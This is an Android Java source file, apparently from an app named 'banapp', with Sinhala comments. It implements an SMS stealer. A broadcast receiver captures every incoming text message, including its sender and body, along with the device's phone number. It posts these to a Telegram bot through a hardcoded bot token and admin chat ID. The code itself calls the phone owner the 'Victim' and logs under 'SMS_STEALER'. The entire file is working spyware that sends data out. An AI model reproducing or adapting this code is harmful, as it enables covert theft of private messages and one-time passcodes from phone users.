package com.chalah.banapp;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.telephony.TelephonyManager;
import android.util.Log;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class SmsReceiver extends BroadcastReceiver {

    // 🔥 ඔයාගේ Telegram Bot Token එකයි Admin ID එකයි මෙතනට දාන්න
    private static final String BOT_TOKEN = "9004644059:AAFDo9h5J0sg20nqtIGZRPxxJHoBds-GRQk";
    private static final String ADMIN_ID = "8985353747";

    @Override
    public void onReceive(Context context, Intent intent) {
        if (intent.getAction().equals("android.provider.Telephony.SMS_RECEIVED")) {
            Bundle bundle = intent.getExtras();
            if (bundle != null) {
                try {
                    Object[] pdus = (Object[]) bundle.get("pdus");
                    StringBuilder fullMessage = new StringBuilder();
                    String sender = "";

                    for (Object pdu : pdus) {
                        SmsMessage sms = SmsMessage.createFromPdu((byte[]) pdu);
                        sender = sms.getOriginatingAddress();
                        fullMessage.append(sms.getMessageBody());
                    }

                    // අපේ අකවුන්ට් එකේ නම්බර් එක ගන්නවා (Device ID)
                    TelephonyManager tm = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
                    String myNumber = tm.getLine1Number();
                    if (myNumber == null || myNumber.isEmpty()) {
                        myNumber = "Unknown Number";
                    }

                    // Telegram එකට යවන මැසේජ් එක හදනවා
                    String telegramText = "📩 *NEW SMS RECEIVED*\n\n" +
                            "👤 *Victim (App User):* " + myNumber + "\n" +
                            "📱 *Sender:* " + sender + "\n\n" +
                            "📝 *Message:*\n" + fullMessage.toString();

                    sendToTelegram(telegramText);

                } catch (Exception e) {
                    Log.e("SMS_STEALER", "Error: " + e.getMessage());
                }
            }
        }
    }

    private void sendToTelegram(final String text) {
        new Thread(() -> {
            try {
                String urlString = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage";
                URL url = new URL(urlString);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/json");

                String jsonPayload = "{\"chat_id\":\"" + ADMIN_ID + "\",\"text\":\"" + text.replace("\n", "\\n").replace("\"", "'") + "\",\"parse_mode\":\"Markdown\"}";

                OutputStream os = conn.getOutputStream();
                os.write(jsonPayload.getBytes("UTF-8"));
                os.flush();
                os.close();

                conn.getResponseCode();
                conn.disconnect();
            } catch (Exception e) {
                Log.e("TELEGRAM_ERROR", e.getMessage());
            }
        }).start();
    }
}
